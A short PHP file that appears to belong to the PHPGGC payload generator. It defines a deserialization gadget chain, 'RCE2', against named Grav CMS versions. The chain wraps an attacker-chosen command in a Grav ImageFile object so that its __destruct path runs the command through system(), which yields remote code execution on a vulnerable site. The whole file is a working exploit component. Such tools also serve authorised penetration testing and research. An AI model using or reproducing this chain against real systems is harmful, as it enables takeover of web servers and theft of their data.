<?php

namespace GadgetChain\Grav;

class RCE2 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '1.6.0 <= 1.7.53.12+, 2.0.0 <= 2.1.2';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Core classes only. The command runs through system(), followed by a comment.';

    public function generate(array $parameters)
    {
        return new \Grav\Common\Page\Medium\ImageFile($parameters['command']);
    }
}
